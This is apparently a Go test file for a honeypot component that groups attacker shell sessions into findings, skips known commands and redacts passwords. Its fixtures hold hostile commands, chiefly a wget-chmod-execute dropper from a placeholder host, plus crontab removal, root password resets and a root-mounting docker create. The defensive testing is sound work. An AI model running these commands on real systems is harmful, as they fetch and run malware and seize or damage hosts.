package main

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"
)

var labT0 = time.Date(2026, 12, 22, 10, 0, 0, 0, time.UTC)

// labVisitOf types cmds as one visit and closes it.
func labVisitOf(b *brain, at time.Time, trap, ip string, cmds ...string) {
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, c := range cmds {
		b.labSee(at, trap, ip, c)
	}
	b.labTick(at.Add(labQuiet))
}

const labDrop = "cd /tmp; wget http://198.51.100.9/a1; chmod 777 a1; ./a1 pool"

func TestLabQueueGroupsAVisit(t *testing.T) {
	b := testBrain(t)
	b.labSee(labT0, "ssh", "198.51.100.7", "uname -a")
	b.labSee(labT0, "ssh", "198.51.100.7", labDrop)
	b.labSee(labT0.Add(20*time.Minute), "ssh", "198.51.100.7", "crontab -r")
	b.labTick(labT0.Add(45 * time.Minute))
	if len(b.lab.Finds) != 0 {
		t.Fatal("the visit is not over yet")
	}
	b.labTick(labT0.Add(51 * time.Minute))
	if len(b.lab.Finds) != 1 {
		t.Fatalf("%d finds", len(b.lab.Finds))
	}
	f := b.lab.Finds[0]
	if f.Kind != "new" || f.Trap != "ssh" || f.Others != 1 || len(f.Steps) != 5 || f.Steps[4] != "crontab -r" || f.ID == "" || f.Why == "" {
		t.Fatalf("%+v", f)
	}
	if !strings.HasPrefix(f.Title, "wget ") {
		t.Errorf("the title is the step that does something, not %q", f.Title)
	}
}

func TestLabQueueSkipsTheKnown(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	labVisitOf(b, labT0, "ssh", "198.51.100.8", strings.ReplaceAll(labDrop, "a1", "a22"))
	labVisitOf(b, labT0, "ssh", "198.51.100.9", "uname -a", "id", "free -m")
	b.allowIPs["203.0.113.5"] = true
	labVisitOf(b, labT0, "ssh", "203.0.113.5", "crontab -l")
	if len(b.lab.Finds) != 1 || len(b.lab.Known["ssh"]) != 1 {
		t.Fatalf("%d finds, known %v", len(b.lab.Finds), b.lab.Known)
	}
}

// labWord makes a word no other call makes, without digits.
func labWord(n int) string {
	s := "q"
	for i := 0; i < 5; i++ {
		s += string(rune('a' + n%26))
		n /= 26
	}
	return s
}

func labFresh(n int) string {
	return fmt.Sprintf("pkill %s %s %s %s", labWord(n*4), labWord(n*4+1), labWord(n*4+2), labWord(n*4+3))
}

func TestLabQueueLimits(t *testing.T) {
	b := testBrain(t)
	for i := 0; i < 5; i++ {
		labVisitOf(b, labT0.Add(time.Duration(i)*time.Hour), "ssh", "198.51.100.7", labFresh(i))
	}
	if len(b.lab.Finds) != 3 || b.lab.Dropped["2026-12-22"] != 2 || len(b.lab.Known["ssh"]) != 3 {
		t.Fatalf("%d finds, dropped %v, known %d", len(b.lab.Finds), b.lab.Dropped, len(b.lab.Known["ssh"]))
	}
	labVisitOf(b, labT0.Add(6*time.Hour), "ssh", "198.51.100.8", labFresh(4))
	if len(b.lab.Finds) != 4 {
		t.Fatal("what one address hid must still be found on another")
	}
	b = testBrain(t)
	for i := 0; i < 21; i++ {
		labVisitOf(b, labT0, "ssh", fmt.Sprintf("198.51.100.%d", i+1), labFresh(i))
	}
	if len(b.lab.Finds) != 20 {
		t.Fatalf("%d finds in a day", len(b.lab.Finds))
	}
	b = testBrain(t)
	for i := 0; i < 220; i++ {
		labVisitOf(b, labT0.AddDate(0, 0, i/15), "ssh", fmt.Sprintf("198.51.100.%d", i%15+1), labFresh(i))
	}
	if len(b.lab.Finds) != 200 || len(b.lab.Days) > 2 {
		t.Fatalf("%d waiting, %d days", len(b.lab.Finds), len(b.lab.Days))
	}
}

func TestLabQueueSurvivesAFlood(t *testing.T) {
	b := testBrain(t)
	for i := 0; i < 5000; i++ {
		b.labSee(labT0, "ssh", "198.51.100.7", labFresh(i))
	}
	start := time.Now()
	b.labTick(labT0.Add(time.Hour))
	if d := time.Since(start); d > 200*time.Millisecond {
		t.Errorf("closing took %s", d)
	}
	if n := len(b.lab.Finds[0].Shapes); n != 60 {
		t.Errorf("%d shapes", n)
	}
	if !b.lab.Finds[0].Cut {
		t.Error("the find must say something is missing")
	}
	for i := 0; i < 3000; i++ {
		b.labSee(labT0, "ssh", fmt.Sprintf("203.0.%d.%d", i/250, i%250+1), "id")
	}
	if len(b.labOpen) > labOpenMax {
		t.Errorf("%d visits open", len(b.labOpen))
	}
}

func TestLabKnownIsBounded(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labFresh(9999))
	keep := b.lab.Finds[0].Shapes[0]
	for tr := 0; tr < 8; tr++ {
		for i := 0; i < 1100; i++ {
			trap := fmt.Sprintf("t%d", tr)
			if tr == 0 {
				trap = "ssh"
			}
			b.labKnow(trap, labFresh(i))
		}
	}
	n := 0
	for tr, k := range b.lab.Known {
		n += len(k)
		if len(k) > labKnownTrap {
			t.Errorf("%s: %d", tr, len(k))
		}
	}
	if n > labKnownMax {
		t.Errorf("%d in all", n)
	}
	if !b.labKnows("ssh", keep) {
		t.Error("a shape waiting in the queue was forgotten")
	}
}

func TestLabNeverKeepsPasswords(t *testing.T) {
	b := testBrain(t)
	for i, c := range []string{
		`echo "root:Sup3rPw99"|chpasswd|bash`, `echo root:Sup3rPw99 | chpasswd`, `echo -e "x\nSup3rPw99\nSup3rPw99"|passwd|bash`,
		"chpasswd <<'__G__'\nroot:Sup3rPw99\n__G__", "passwd root <<EOF\nSup3rPw99\nSup3rPw99\nEOF",
		`sh -c 'echo "root:Sup3rPw99" | chpasswd'`,
	} {
		labVisitOf(b, labT0, "ssh", fmt.Sprintf("198.51.100.%d", i+1), c)
	}
	labVisitOf(b, labT0, "ssh", "198.51.100.77", "chpasswd <<'X'", "root:Sup3rPw99", "X")
	if len(b.lab.Finds) == 0 {
		t.Fatal("no finds")
	}
	j, _ := json.Marshal(b.lab)
	if strings.Contains(string(j), "Sup3rPw99") {
		t.Fatalf("a password was kept: %s", j)
	}
}

func TestLabCutsLongText(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", "crontab -r; echo "+strings.Repeat("è", 20000))
	f, n := b.lab.Finds[0], 0
	for _, s := range f.Steps {
		n += len(s)
	}
	if !f.Cut || n > labTextMax || strings.ToValidUTF8(f.Steps[1], "?") != f.Steps[1] {
		t.Fatalf("cut %v, %d bytes", f.Cut, n)
	}
	labVisitOf(b, labT0, "ssh", "198.51.100.8", "perl x"+strings.Repeat("; pkill abc", 90))
	if n := len(b.lab.Finds[1].Steps); n != labStepsMax {
		t.Fatalf("%d steps", n)
	}
}

func TestLabReadsTheLogs(t *testing.T) {
	b := testBrain(t)
	long := "wget http://198.51.100.9/a; " + strings.Repeat("echo abc; ", 50) + "crontab -r"
	ev := func(status, id, cmd string) string {
		j, _ := json.Marshal(map[string]any{"event": map[string]any{"Protocol": "SSH", "Status": status, "ID": id, "SourceIp": "198.51.100.7", "User": "root", "Command": cmd}})
		return string(j)
	}
	b.onShell(ev("Start", "1", long))
	b.onShell(ev("Interaction", "2", "pkill -9 abc def"))
	lure := func(trap, action, detail string) {
		j, _ := json.Marshal(map[string]string{"trap": trap, "ip": "198.51.100.8", "action": action, "detail": detail})
		b.onLure(string(j))
	}
	lure("docker", "create", "alpine | sh -c cat a | grep b | sh | mounts /")
	lure("miss", "path", "GET /x.sh?wget")
	lure("maze", "pages", "3")
	b.mu.Lock()
	b.labTick(time.Now().Add(time.Hour))
	b.mu.Unlock()
	if len(b.lab.Finds) != 2 {
		t.Fatalf("%d finds", len(b.lab.Finds))
	}
	for _, f := range b.lab.Finds {
		s := strings.Join(f.Steps, "\n")
		if f.Trap == "ssh" && (!strings.Contains(s, "crontab -r") || !strings.Contains(s, "pkill -9")) {
			t.Errorf("ssh text cut: %q", s)
		}
		if f.Trap == "docker" && s != "docker create alpine (mounts /)\nsh -c cat a | grep b | sh" {
			t.Errorf("docker: %q", s)
		}
	}
}
